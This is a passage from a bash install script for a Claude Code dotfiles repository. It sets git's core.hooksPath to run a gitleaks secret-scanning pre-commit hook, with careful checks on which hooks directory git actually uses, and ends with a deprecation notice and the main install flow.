# whether or not ~/.claude has been migrated off the legacy whole-repo symlink
# yet. That is the property AB#523 asked for: "the only control that helps a
# still-symlinked machine."
GIT_HOOKS_DIR="scripts/git-hooks"

# AB#706: does a commit in $REPO_DIR actually run OUR pre-commit? A string
# compare of core.hooksPath against "scripts/git-hooks" is wrong both ways.
# Too strict: Claude Code's worktree creation rewrites the shared .git/config's
# value to the ABSOLUTE path of that same directory, which --check FAILed and
# apply sent to "resolve by hand". Too lax, for any re-implementation of git's
# path rules in this script: git expands `~user/` and `%(prefix)/`, keeps a
# trailing newline that `$(git config --get)` strips, reads include.path,
# includeIf and config.worktree overrides that `git config --local --get` never
# sees, and roots a relative value at core.worktree — each of which once let
# --check say "ok" while git ran something else. So nothing here interprets
# the value: git is asked which hooks DIRECTORY it searches.
#
# Values that are COMPARED or used as paths (the configured value, git's
# hooks dir) travel in HOOKS_* globals filled by hooks_capture, not through a
# bare `$(…)`: a substitution strips trailing newlines, which is exactly the
# difference between "scripts/git-hooks" and the hook-less
# "scripts/git-hooks<newline>". Message fragments may use `$(…)` freely.

# Every git call in this section drops GIT_DIR / GIT_WORK_TREE /
# GIT_COMMON_DIR, so an exported repository selection (an install.sh run from
# inside a git hook, say) cannot point it at another repository. That is all it
# does: config injected through the environment (`git -c`,
# GIT_CONFIG_PARAMETERS, GIT_CONFIG_COUNT/KEY_n/VALUE_n, GIT_CONFIG_GLOBAL/
# SYSTEM) still reaches git — deliberately, since the environment may pass
# needed settings such as safe.directory that way. hooks_probe instead refuses
# a core.hooksPath that comes from there (HOOKS_RC 4).
hooks_git() {
  (
    unset GIT_DIR GIT_WORK_TREE GIT_COMMON_DIR
    git "$@"
  )
}

# Runs `hooks_git "$@"` and sets HOOKS_OUT to its stdout minus exactly ONE
# trailing newline (git's record terminator); the `x` sentinel keeps any
# newline that belongs to the value itself. Returns git's failure as 1 with
# HOOKS_OUT empty.
hooks_capture() {
  HOOKS_OUT="$(hooks_git "$@" 2>/dev/null && printf x)" || { HOOKS_OUT=""; return 1; }
  HOOKS_OUT="${HOOKS_OUT%x}"
  HOOKS_OUT="${HOOKS_OUT%$'\n'}"
}

# Which hooks directory does git search for $REPO_DIR, and is it ours?
# `rev-parse --git-path hooks` goes through git's own path machinery with the
# effective core.hooksPath applied; `--path-format=absolute` (git >= 2.31)
# makes it absolute. It is the DIRECTORY that is judged, never the resolved
# pre-commit file: `--git-path hooks/pre-commit` resolves a symlinked
# pre-commit to its target, so a foreign dir (or .git/hooks) holding a symlink
# or hardlink to our pre-commit beside its own real hooks would compare equal
# file-wise — and repointing it would silently drop those hooks. Directory
# identity (`-ef`, device+inode) is what git's lookup of EVERY hook depends on.
# Asked from the work tree with explicit --git-dir/--work-tree, the way
# `git commit` resolves a relative value: a plain `git -C "$REPO_DIR"
# rev-parse` resolves it against $REPO_DIR instead, which differs when
# core.worktree points elsewhere.
# The absolute answer alone is not the kernel's view: git's forgiving realpath
# collapses `..` after a missing component or a FILE, so
# "README.md/../scripts/git-hooks" reads as our dir while the hook lookup
# itself (a plain path under the work tree) finds nothing there. So the
# UNRESOLVED answer is also taken, joined onto the work tree exactly as git's
# lookup sees it, and that path — HOOKS_DIR — must be ours by `-ef` (a real
# stat) too. HOOKS_DIR is also what the real-hook check lists and what
# messages show: the place git actually looks.
# Sets HOOKS_DIR (empty if git could not answer) and returns 0 = git searches
# $REPO_DIR/$GIT_HOOKS_DIR; 1 = another directory; 2 = git could not answer;
# 3 = our pre-commit is missing, so nothing can be "ours". All but 0 are
# fail-closed "not ours". An older git does not fail on --path-format:
# rev-parse echoes unknown flags back with exit 0, so an absolute answer that
# is not an absolute path is rc 2 — never a fallback to comparing strings.
git_hooks_dir_is_ours() {
  local top gitdir abs ours="$REPO_DIR/$GIT_HOOKS_DIR"
  HOOKS_DIR=""
  hooks_capture -C "$REPO_DIR" rev-parse --show-toplevel || return 2
  top="$HOOKS_OUT"
  hooks_capture -C "$REPO_DIR" rev-parse --absolute-git-dir || return 2
  gitdir="$HOOKS_OUT"
  [ -n "$top" ] && [ -n "$gitdir" ] || return 2
  hooks_capture --git-dir="$gitdir" --work-tree="$top" -C "$top" \
    rev-parse --path-format=absolute --git-path hooks || return 2
  case "$HOOKS_OUT" in
    /*) abs="$HOOKS_OUT" ;;
    *) return 2 ;;
  esac
  hooks_capture --git-dir="$gitdir" --work-tree="$top" -C "$top" \
    rev-parse --git-path hooks || return 2
  case "$HOOKS_OUT" in
    '') return 2 ;;
    /*) HOOKS_DIR="$HOOKS_OUT" ;;
    *) HOOKS_DIR="$top/$HOOKS_OUT" ;;
  esac
  [ -e "$ours/pre-commit" ] || return 3
  [ "$abs" -ef "$ours" ] && [ "$HOOKS_DIR" -ef "$ours" ]
}

# A value quoted for a one-line message: '…' normally, bash's $'…' form when
# it carries a newline or other control character.
show_hookspath() {
  case "$1" in
    *[![:print:]]*) printf '%q' "$1" ;;
    *) printf "'%s'" "$1" ;;
  esac
}

# Where the effective core.hooksPath comes from (git's --show-origin, e.g.
# "file:.git/config.worktree"), for messages.
hookspath_origin() {
  local o
  o="$(hooks_git -C "$REPO_DIR" config --show-origin --get core.hooksPath 2>/dev/null | head -n 1 | cut -f1)" || true
  printf '%s' "${o:-an unknown origin}"
}

# The prologue shared by install_git_hooks and check_git_hooks. Sets:
#   HOOKS_GOT    .git/config's own [core] value — the one install.sh writes
#   HOOKS_EFF    the value git actually uses (includes, config.worktree, global)
#   HOOKS_NOTE   " (from <origin>…)" when those differ, else empty
#   HOOKS_SHOWN  the effective value for messages ("unset" when empty) + note
#   HOOKS_SCOPE  git's --show-scope for the effective value (local, worktree,
#                global, system, command; empty when unset)
#   HOOKS_DIR    the hooks directory git searches (see git_hooks_dir_is_ours)
#   HOOKS_RC     git_hooks_dir_is_ours's verdict, or 4 = the effective value
#                comes from the ENVIRONMENT of this run (scope "command": `git
#                -c`, GIT_CONFIG_PARAMETERS, GIT_CONFIG_COUNT/KEY_n/VALUE_n; or
#                global/system redirected by GIT_CONFIG_GLOBAL/SYSTEM). That is
#                not what a plain commit in this repo will use, so it is neither
#                judged nor written over.
# HOOKS_GOT non-empty with a note means something ABOVE .git/config's [core]
# value wins (config.worktree, a later include): a write there changes nothing.
hooks_probe() {
  hooks_capture -C "$REPO_DIR" config --local --get core.hooksPath || true
  HOOKS_GOT="$HOOKS_OUT"
  hooks_capture -C "$REPO_DIR" config --get core.hooksPath || true
  HOOKS_EFF="$HOOKS_OUT"
  HOOKS_SCOPE=""
  hooks_capture -C "$REPO_DIR" config --show-scope --get core.hooksPath && HOOKS_SCOPE="${HOOKS_OUT%%$'\t'*}"
  HOOKS_NOTE=""
  if [ "$HOOKS_GOT" != "$HOOKS_EFF" ]; then
    HOOKS_NOTE=" (from $(hookspath_origin)"
    [ -z "$HOOKS_GOT" ] || HOOKS_NOTE="$HOOKS_NOTE, overriding .git/config's $(show_hookspath "$HOOKS_GOT")"
    HOOKS_NOTE="$HOOKS_NOTE)"
  fi
  if [ -n "$HOOKS_EFF" ]; then
    HOOKS_SHOWN="$(show_hookspath "$HOOKS_EFF")$HOOKS_NOTE"
  else
    HOOKS_SHOWN="unset$HOOKS_NOTE"
  fi
  HOOKS_RC=0
  HOOKS_DIR=""
  case "$HOOKS_SCOPE" in
    command) HOOKS_RC=4; return 0 ;;
    global) [ -z "${GIT_CONFIG_GLOBAL+set}" ] || { HOOKS_RC=4; return 0; } ;;
    system) [ -z "${GIT_CONFIG_SYSTEM+set}" ] || { HOOKS_RC=4; return 0; } ;;
  esac
  git_hooks_dir_is_ours || HOOKS_RC=$?
}

# rc 2 and 4: say why nothing was judged. (rc 3 is reported once, by the
# "pre-commit is missing or not executable" line that follows.)
hookspath_unverifiable() {
  if [ "$HOOKS_RC" -eq 4 ]; then
    bad "core.hooksPath is $HOOKS_SHOWN, supplied by this run's environment (scope '$HOOKS_SCOPE': git -c, GIT_CONFIG_PARAMETERS, GIT_CONFIG_COUNT/KEY_n/VALUE_n, or GIT_CONFIG_GLOBAL/GIT_CONFIG_SYSTEM) — not what a plain commit here uses, so install.sh neither judges nor writes it; re-run without it"
  else
    bad "core.hooksPath: could not ask git which hooks directory it searches (no resolvable work tree/git dir for $REPO_DIR, or a git older than 2.31 without 'rev-parse --path-format'; this is $(git --version 2>/dev/null || echo 'no git')) — treating the wiring as NOT ours"
  fi
}

# Writes the canonical spelling to .git/config, then asks git again: a
# higher-precedence source (config.worktree, a later include) can still win
# over .git/config's [core] value, or core.worktree can root the relative
# value somewhere else, and then the write changed nothing git does.
set_hookspath_canonical() {
  act "git config --local core.hooksPath $GIT_HOOKS_DIR"
  do_apply || return 0
  # git can refuse the write (several core.hooksPath values in .git/config:
  # exit 5; a malformed environment config: exit 129). Under `set -e` that
  # would abort before the FAIL summary, so it is reported, not fatal.
  hooks_git -C "$REPO_DIR" config --local core.hooksPath "$GIT_HOOKS_DIR" || {
    bad "could not write core.hooksPath=$GIT_HOOKS_DIR to .git/config (git config exited $?; e.g. .git/config holds several core.hooksPath values, which git will not replace with one) — resolve by hand, then re-run"
    return 0
  }
  hooks_probe
  [ "$HOOKS_RC" -eq 0 ] || bad "set core.hooksPath=$GIT_HOOKS_DIR in .git/config, but git still looks for $(show_hookspath "$HOOKS_DIR/pre-commit"), not $GIT_HOOKS_DIR/pre-commit (effective core.hooksPath from $(hookspath_origin)); resolve by hand, then re-run"
}

# A hooks directory that is not ours is only a real conflict if it contains an
# actual hook (anything NOT ending .sample — those are git's own inert
# templates, installed by every `git init`/worktree add). Treating "hooksPath
# is set" by itself as a conflict would hard-fail the common case where it is
# pinned to git's own stock hooks dir (git itself, or another tool, can set
# core.hooksPath=<repo>/.git/hooks verbatim). A symlink or hardlink counts like
# any other entry — even one to our own pre-commit — because git runs whatever
# that directory holds. $1 is git's own absolute hooks dir (HOOKS_DIR), never
# a re-resolution of the configured value: resolving a relative value against
# the caller's cwd once judged "no real hook" and silently repointed a real
# Husky install.
hookspath_has_real_hook() {
  local f
  [ -d "$1" ] || return 1
  for f in "$1"/*; do
    [ -e "$f" ] || continue
    case "$f" in
      *.sample) continue ;;
    esac
    return 0
  done
  return 1
}

# Names the real (non-.sample) hooks in hooks dir $1, one per line — used to
# tell a human WHAT would be shadowed, not just that something would be.
list_real_hooks() {
  local f
  [ -d "$1" ] || return 0
  for f in "$1"/*; do
    [ -e "$f" ] || continue
    case "$f" in
      *.sample) continue ;;
    esac
    printf '%s\n' "$f"
  done
}

install_git_hooks() {
  say "== Git hooks (secret-scan pre-commit) =="
  local want="$GIT_HOOKS_DIR"
  hooks_probe
  if [ "$HOOKS_RC" -eq 2 ] || [ "$HOOKS_RC" -eq 4 ]; then
    hookspath_unverifiable
  elif [ "$HOOKS_RC" -eq 3 ]; then
    say "  (core.hooksPath left as is: $want/pre-commit is missing — see below)"
  elif [ "$HOOKS_RC" -eq 0 ] && [ "$HOOKS_EFF" = "$want" ]; then
    ok "core.hooksPath already set to $want$HOOKS_NOTE"
  elif [ -n "$HOOKS_GOT" ] && [ -n "$HOOKS_NOTE" ]; then
    # Set ABOVE .git/config's [core] value (see hooks_probe): a write cannot
    # change what git does, so say where the value lives instead. Still ours
    # = a spelling to fix by hand; not ours = refuse.
    if [ "$HOOKS_RC" -eq 0 ]; then
      warn "core.hooksPath is $HOOKS_SHOWN — the same directory as $want, but install.sh only writes .git/config; normalise it to '$want' at that origin by hand"
    else
      bad "core.hooksPath is $HOOKS_SHOWN — git looks for $(show_hookspath "$HOOKS_DIR/pre-commit"), not $want/pre-commit; install.sh only writes .git/config, so resolve by hand, then re-run"
    fi
  elif [ "$HOOKS_RC" -eq 0 ]; then
    # Same directory, different spelling (AB#706) — not a conflict. Normalise
    # to the canonical relative spelling, which survives the checkout moving
    # and resolves per-worktree.
    say "  (core.hooksPath was $HOOKS_SHOWN — the same directory as $want, spelled differently)"
    set_hookspath_canonical
  elif hookspath_has_real_hook "$HOOKS_DIR"; then
    # Not ours, and git's hooks dir — the configured one, or (UNSET) git's own
    # .git/hooks, where commit signing, git-lfs or another scanner may live —
    # holds a real hook. Repointing would silently stop it running.
    bad "core.hooksPath is $HOOKS_SHOWN, and git's hooks dir $(show_hookspath "$HOOKS_DIR") already holds a real hook — repointing it to $want would silently stop that hook running; move it under $want/ (or resolve by hand), then re-run"
    say "  shadowed: $(list_real_hooks "$HOOKS_DIR" | tr '\n' ' ')"
  else
    [ -z "$HOOKS_EFF" ] || say "  (core.hooksPath was $HOOKS_SHOWN, which holds no real hook — safe to repoint)"
    set_hookspath_canonical
  fi

  if [ -x "$REPO_DIR/$want/pre-commit" ]; then
    ok "$want/pre-commit is executable"
  else
    bad "$want/pre-commit is missing or not executable"
  fi

  if command -v gitleaks >/dev/null 2>&1; then
    ok "gitleaks is available — the pre-commit scan is active"
  else
    warn "gitleaks is not on PATH — the pre-commit hook will WARN and let commits through unscanned until it is installed (e.g. 'brew install gitleaks')"
  fi
  say ""
}

check_git_hooks() {
  # Same prologue and verdict as install_git_hooks: "ok" means git searches
  # OUR hooks directory, not that some string matched.
  local want="$GIT_HOOKS_DIR" fix
  hooks_probe
  # The advice must match what apply would do: point at install.sh only where
  # apply would fix it, never for a state apply refuses ("resolve by hand").
  fix="run 'bash scripts/install.sh'"
  if [ -n "$HOOKS_GOT" ] && [ -n "$HOOKS_NOTE" ]; then
    fix="install.sh only writes .git/config, so resolve by hand at that origin"
  elif [ "$HOOKS_RC" -eq 1 ] && hookspath_has_real_hook "$HOOKS_DIR"; then
    fix="that directory holds a real hook install.sh will not repoint over, so resolve by hand"
  fi
  if [ "$HOOKS_RC" -eq 2 ] || [ "$HOOKS_RC" -eq 4 ]; then
    hookspath_unverifiable
  elif [ "$HOOKS_RC" -eq 3 ]; then
    say "  (core.hooksPath not judged: $want/pre-commit is missing — see below)"
  elif [ "$HOOKS_RC" -eq 0 ] && [ "$HOOKS_EFF" = "$want" ]; then
    ok "core.hooksPath is $want$HOOKS_NOTE"
  elif [ "$HOOKS_RC" -eq 0 ]; then
    # Works today, so not a failure (Claude Code's absolute rewrite lands here
    # and must keep --check green) — but only the relative spelling is pinned
    # to this checkout: an absolute or symlinked spelling resolves through
    # whatever that path names at commit time, and a symlink on it can be
    # repointed later without touching git config at all.
    warn "core.hooksPath is $HOOKS_SHOWN — the same directory as $want, so git runs its pre-commit today, but a spelling other than '$want' can be repointed later (e.g. through a symlink); $fix"
  else
    bad "core.hooksPath is $HOOKS_SHOWN (expected $want) — git looks for $(show_hookspath "$HOOKS_DIR/pre-commit"), not $want/pre-commit; $fix"
  fi
  if [ -x "$REPO_DIR/$want/pre-commit" ]; then
    ok "$want/pre-commit is executable"
  else
    bad "$want/pre-commit is missing or not executable"
  fi
  if command -v gitleaks >/dev/null 2>&1; then
    ok "gitleaks is available — the pre-commit scan is active"
  else
    warn "gitleaks is not on PATH — pre-commit secret scanning is inert on this machine until it is installed"
  fi
}

# ── Deprecation notice ────────────────────────────────────────────────────────
# We never edit the user's shell rc — just tell them what to remove.
deprecation_notice() {
  local rc="$HOME/.zshrc"
  [ -f "$rc" ] || return 0
  grep -qE 'shell-sync\.sh|^[[:space:]]*claude\(\)' "$rc" || return 0
  say "== Deprecation =="
  warn "$rc still wires up the retired auto-sync wrapper."
  say "  Remove the 'source .../shell-sync.sh' line (and any claude() wrapper) by hand."
  say "  Sync is now plain 'git pull' in $REPO_DIR, plus 'bash scripts/install.sh'"
  say "  whenever the projection map changes."
  say ""
}

# ── Main ──────────────────────────────────────────────────────────────────────
main() {
  if [ "$MODE" = print-projection ]; then
    print_projection
    return 0
  fi

  say "dotfiles-claude install ($MODE)"
  say "  repo:    $REPO_DIR"
  say "  runtime: $CLAUDE_DIR"
  say ""

  if [ "$MODE" = check ]; then
    check_projection
    return $?
  fi

  migrate_from_symlink || return 1
  project_tree
  generate_settings
  seed_secrets
  register_mcp
  install_git_hooks
  deprecation_notice

  if [ "$fail" -ne 0 ]; then
    say "install FAILED (${#failures[@]} problem(s)):"
    printf '  - %s\n' "${failures[@]}"
    return 1
  fi

  if [ "$MODE" = dry-run ]; then
    say "dry run — nothing was changed."
  else
    say "Done. Verify with: bash scripts/install.sh --check"
  fi
}

# Run main only when executed, not when sourced, so tests can source this file
# and call individual functions (e.g. read_env_value) without running an install.
#
# CAVEAT: source it with NO ARGUMENTS. The argument parser above runs at source
# time regardless of this guard, so `source install.sh --check` still sets MODE,
# and an unrecognised argument still calls `exit 2` — which, when sourced, exits
# the CALLING shell. Sourcing is a test affordance, not a general API.
if [ "${BASH_SOURCE[0]}" = "${0}" ]; then
  main
  exit $?
fi
